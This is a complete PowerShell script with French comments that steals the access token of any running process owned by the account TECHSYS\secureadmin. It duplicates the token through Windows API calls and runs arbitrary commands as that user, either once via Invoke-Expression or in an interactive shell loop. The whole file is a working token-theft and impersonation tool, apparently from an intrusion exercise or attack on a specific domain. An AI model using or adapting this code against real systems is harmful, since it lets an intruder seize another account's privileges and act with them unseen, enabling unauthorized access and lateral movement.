<#
    SecureAdminShell.ps1
    Session interactive en tant que TECHSYS\secureadmin.
    Le vol de token se refait a chaque commande (robuste : si la session SSH
    secureadmin meurt, les commandes echouent proprement au lieu de crasher).
#>
param(
    [switch]$Once,                     # mode one-shot : execute -Command puis sort
    [string]$Command = ''               # commande a executer (mode -Once)
)

$ErrorActionPreference = 'Stop'

if (-not ('SA' -as [type])) {
Add-Type @'
using System;
using System.Runtime.InteropServices;
public class SA {
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr OpenProcess(uint access, bool inherit, int pid);
    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern bool OpenProcessToken(IntPtr h, uint access, out IntPtr tok);
    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern bool DuplicateTokenEx(IntPtr hExisting, uint dwDesiredAccess, IntPtr lpAttr, int impLevel, int tokType, out IntPtr phNew);
    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern bool DuplicateToken(IntPtr hExisting, int impLevel, out IntPtr dup);
    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern bool ImpersonateLoggedOnUser(IntPtr tok);
    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern bool RevertToSelf();
    [DllImport("kernel32.dll")]
    public static extern bool CloseHandle(IntPtr h);
}
'@
}

function Get-Win32Err { [Runtime.InteropServices.Marshal]::GetLastWin32Error() }

function Use-SecureAdmin {
    param([scriptblock]$Action)
    $targets = @(Get-Process -IncludeUserName -ErrorAction SilentlyContinue |
        Where-Object { "$($_.UserName)" -match 'secureadmin' })
    if ($targets.Count -eq 0) { Write-Host "[!] Aucun processus secureadmin vivant." -ForegroundColor Red; return }

    foreach ($t in $targets) {
        $h = [SA]::OpenProcess(0x1F0FFF, $false, $t.Id)
        if ($h -eq [IntPtr]::Zero) { continue }
        $tok = [IntPtr]::Zero
        if (-not [SA]::OpenProcessToken($h, 0x000E, [ref]$tok)) { [void][SA]::CloseHandle($h); continue }

        $dup = [IntPtr]::Zero
        if (-not [SA]::DuplicateTokenEx($tok, 0x0000000C, [IntPtr]::Zero, 3, 3, [ref]$dup)) {
            $dup = [IntPtr]::Zero
            if (-not [SA]::DuplicateToken($tok, 3, [ref]$dup)) {
                [void][SA]::CloseHandle($tok); [void][SA]::CloseHandle($h); continue
            }
        }
        if (-not [SA]::ImpersonateLoggedOnUser($dup)) {
            [void][SA]::CloseHandle($dup); [void][SA]::CloseHandle($tok); [void][SA]::CloseHandle($h); continue
        }

        $id = [System.Security.Principal.WindowsIdentity]::GetCurrent()
        if ("$($id.Name)" -notmatch 'secureadmin') {
            [void][SA]::RevertToSelf(); [void][SA]::CloseHandle($dup)
            [void][SA]::CloseHandle($tok); [void][SA]::CloseHandle($h); continue
        }
        # --- on est secureadmin : execute l'action ---
        try { & $Action } catch { Write-Host "[!] Erreur : $($_.Exception.Message)" -ForegroundColor Red }
        finally {
            [void][SA]::RevertToSelf()
            [void][SA]::CloseHandle($dup); [void][SA]::CloseHandle($tok); [void][SA]::CloseHandle($h)
        }
        return
    }
    Write-Host "[!] Vol de token impossible (tous les PID secureadmin ont refuse)." -ForegroundColor Red
}

# ---------------- mode one-shot ----------------
if ($Once -and $Command) {
    Use-SecureAdmin -Action { Invoke-Expression $Command }
    return
}

# ---------------- mode session interactive ----------------
Write-Host "=== SecureAdmin Shell (chaque commande s'execute en tant que TECHSYS\secureadmin) ===" -ForegroundColor Cyan
Write-Host "=== Tape 'exit' pour quitter | 'whoami' pour verifier ==============================" -ForegroundColor Cyan
Write-Host ""
while ($true) {
    Write-Host "[secureadmin] > " -NoNewline -ForegroundColor Yellow
    $line = Read-Host
    if ($line -eq 'exit' -or $line -eq 'quit') { break }
    if (-not $line) { continue }
    $sb = [scriptblock]::Create($line)
    Use-SecureAdmin -Action $sb
}
Write-Host "[*] Fin de session." -ForegroundColor Cyan
